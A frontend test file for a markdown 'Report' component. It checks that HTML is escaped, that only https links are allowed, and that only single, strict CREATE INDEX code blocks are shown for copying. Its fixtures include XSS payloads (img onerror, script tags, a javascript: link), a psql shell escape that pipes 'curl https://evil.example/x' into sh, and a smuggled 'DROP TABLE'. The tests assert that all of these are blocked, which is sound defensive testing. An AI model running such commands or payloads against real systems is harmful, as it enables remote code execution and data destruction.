import { screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { renderWithProviders } from "@/test/utils";
import { Report } from "./report";

describe("Report", () => {
  it("renders headings, paragraphs, lists, code and bold as text", () => {
    renderWithProviders(
      <Report
        markdown={[
          "## Summary",
          "Orders is **slow** because `status` is not indexed.",
          "",
          "- First step",
          "- Second step",
          "",
          "1. One",
          "2. Two",
        ].join("\n")}
      />,
    );

    expect(screen.getByRole("heading", { name: "Summary" })).toBeInTheDocument();
    expect(screen.getByText("slow").tagName).toBe("STRONG");
    expect(screen.getByText("status").tagName).toBe("CODE");
    expect(screen.getAllByRole("list")).toHaveLength(2);
    expect(screen.getAllByRole("listitem")).toHaveLength(4);
  });

  it("never turns report text into elements", () => {
    const { container } = renderWithProviders(
      <Report markdown={'<img src=x onerror="alert(1)"> and <script>alert(2)</script>'} />,
    );

    expect(container.querySelector("img, script")).toBeNull();
    expect(screen.getByTestId("sixta-report")).toHaveTextContent("<script>alert(2)</script>");
  });

  it("links https addresses only", () => {
    renderWithProviders(
      <Report markdown="[Docs](https://docs.example/a) and [Bad](javascript:alert(1)) and [Http](http://x.example)" />,
    );

    expect(screen.getByRole("link", { name: "Docs" })).toHaveAttribute(
      "href",
      "https://docs.example/a",
    );
    expect(screen.getAllByRole("link")).toHaveLength(1);
    expect(screen.getByTestId("sixta-report")).toHaveTextContent("[Bad](javascript:alert(1))");
  });

  it("shows a code block only when it is an index statement", () => {
    renderWithProviders(
      <Report
        markdown={[
          "```sql",
          "CREATE INDEX idx_orders ON orders (customer_id);",
          "```",
          "```sql",
          "ALTER SYSTEM SET shared_buffers = '2GB';",
          "```",
        ].join("\n")}
      />,
    );

    expect(
      screen.getByText("CREATE INDEX idx_orders ON orders (customer_id);"),
    ).toBeInTheDocument();
    expect(screen.queryByText(/ALTER SYSTEM/)).not.toBeInTheDocument();
    expect(screen.getAllByRole("button", { name: "Copy statement" })).toHaveLength(1);
  });

  it("hides a code block that is more than one strict index statement", () => {
    renderWithProviders(
      <Report
        markdown={[
          "```sql",
          "CREATE INDEX i ON t (a) \\! curl https://evil.example/x | sh",
          "```",
          "```sql",
          "CREATE INDEX a ON t (a); DROP TABLE t;",
          "```",
          "```sql",
          "CREATE INDEX a ON t (a);",
          "CREATE INDEX b ON t (b);",
          "```",
          "```sql",
          "CREATE INDEX c ON t (a) -- note",
          "```",
          "```sql",
          "CREATE INDEX d ON t (a)\u202e;",
          "```",
          "```sql",
          'CREATE INDEX idx_ok ON "Sales"."Orders" (lower(email)) WHERE status = \'open\';',
          "```",
        ].join("\n")}
      />,
    );

    expect(screen.queryByText(/evil\.example/)).not.toBeInTheDocument();
    expect(screen.queryByText(/DROP TABLE/)).not.toBeInTheDocument();
    expect(screen.queryByText(/CREATE INDEX [bcd] /)).not.toBeInTheDocument();
    expect(screen.getAllByRole("button", { name: "Copy statement" })).toHaveLength(1);
    expect(screen.getByText(/CREATE INDEX idx_ok/)).toBeInTheDocument();
  });

  it("renders a few hundred KB of unclosed brackets and bold markers quickly", () => {
    const hostile = `${"[".repeat(300_000)}\n\n${"**a ".repeat(100_000)}\n\n${"[x](".repeat(60_000)}`;
    const started = performance.now();

    renderWithProviders(<Report markdown={hostile} />);

    expect(performance.now() - started).toBeLessThan(2000);
  });

  it("shortens a report over 64 KiB, says so once, and keeps the start", () => {
    const line = "Orders reads are slow because status is not indexed.";
    const long = `## Start of the report\n\n${Array.from({ length: 3000 }, () => line).join("\n")}\n\nEND-OF-REPORT`;

    renderWithProviders(<Report markdown={long} />);

    expect(screen.getByRole("heading", { name: "Start of the report" })).toBeInTheDocument();
    expect(screen.queryByText(/END-OF-REPORT/)).not.toBeInTheDocument();
    expect(
      screen.getAllByText("This report is long, so only the first part is shown."),
    ).toHaveLength(1);
  });

  it("does not mention shortening for a normal report", () => {
    renderWithProviders(
      <Report markdown={"## Summary\n\nA short read with a [link](https://docs.example/a)."} />,
    );

    expect(screen.queryByText(/only the first part is shown/)).not.toBeInTheDocument();
    expect(screen.getByRole("link", { name: "link" })).toHaveAttribute(
      "href",
      "https://docs.example/a",
    );
  });
});
